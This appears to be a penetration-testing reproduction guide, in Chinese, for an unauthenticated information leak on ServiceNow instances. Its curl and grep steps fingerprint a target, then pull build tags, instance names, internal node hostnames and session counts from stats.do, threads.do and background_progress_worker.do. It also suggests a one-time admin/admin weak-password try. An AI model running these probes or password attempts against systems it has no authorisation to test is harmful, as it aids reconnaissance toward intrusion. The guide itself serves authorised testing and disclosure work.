# ServiceNow 未授权运维端点信息泄露（复现手册）
# 适用：ServiceNow 托管/自建实例（Server: snow_adc，glide-* 构建）

## 0. 前置
- 能直连目标 443，无需任何 Cookie / token / 账号
- 允许 .do 后缀到达后端（企业 WAF 可能拦）

## 1. 指纹确认（同时验证是否为 ServiceNow）
T=https://<TARGET_HOST>
curl -sk -D - -o /dev/null "$T/" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

期望：
  HTTP/1.1 302 Found
  Server: snow_adc
  Location: /auth_redirect.do?...（再跳 IdP SAML/OIDC）
  Set-Cookie: BIGipServerpool_<instance>=...; glide_user_route=...
  X-Is-Logged-In: false
说明：Location 中 RelayState 常带真实 instance 名（<instance>.service-now.com），可与 CNAME 交叉验证。

## 2. 三个端点（核心）
curl -sk -D - -o stats.html  "$T/stats.do"
curl -sk -o threads.html -w "%{http_code} %{size_download}\n" "$T/threads.do"
curl -sk -o bgpw.html    -w "%{http_code} %{size_download}\n" "$T/background_progress_worker.do"

## 3. stats.do 里要抓的字段（用 grep 快速提取）
grep -oE 'Build (name|date|tag):[^<]*'         stats.html
grep -oE 'Instance (name|State):[^<]*'         stats.html
grep -oE 'Connected to cluster node:[^<]*'     stats.html
grep -oE 'Central scheduler assigner node:[^<]*' stats.html
grep -oE 'Database Connection Pool\(s\):.*'    stats.html
grep -oE 'Logged in sessions:[^<]*'            stats.html
grep -oE 'java\.base@[0-9.]+'                  stats.html

情报含义：
  Build tag        -> 精确补丁级别，决定已知 CVE 是否适用
  Instance name    -> 真实实例域名 <instance>.service-now.com
  cluster node     -> 节点编号，判断是否多节点 HA
  scheduler node   -> 内部主机名（形如 appXXXXXX.<dc>.service-now.com:实例+节点），内网定位线索
  DB pool / sessions -> 实例规模、活跃时段

## 4. threads.do
200 且正文含 com.glide.* 即成立，通常 100KB+，直接暴露内部类名/锁/线程池实现。
不落全文也可：grep -c 'com\.glide\.' threads.html

## 5. 阴性对照（必做，防止误判）
curl -sk -o /dev/null -w "%{http_code}\n" "$T/api/now/table/sys_user?sysparm_limit=1"
# 期望 401：{"error":{"message":"User is not authenticated",...},"status":"failure"}
curl -sk -o /dev/null -w "%{http_code}\n" "$T/api/now/table/kb_knowledge?sysparm_limit=1"   # 期望 401
curl -sk -o /dev/null -w "%{http_code}\n" "$T/navpage.do"    # 期望 302 -> IdP
curl -sk -o /dev/null -w "%{http_code}\n" "$T/kb_view.do"    # 期望 302 -> IdP
对照成立 => 暴露面仅限 stats/threads/background_progress_worker 一类运维端点。

## 6. 边界（别浪费时间）
- 这三条端点拿不到业务数据、拿不到凭据；业务表 REST 受 ACL，匿名 401。
- 本地口令登录若仍开启，admin/admin 等弱口令可试一次（会返回「用户名或密码无效」），
  但这属于弱口令面，与本条信息泄露分开记录；别把 401/失败当成"未授权成功"。
- 版本已是近期 patch 时，别硬套老 CVE（如 CVE-2025-3648、CVE-2025-12420 一类），
  先按 build tag 对日期再判断。

## 7. 记录模板
target / 302 页面上的 instance 名 / build name+tag / cluster node / scheduler host /
DB pool 与 active session / threads.do 字节数 / 对照 401 证据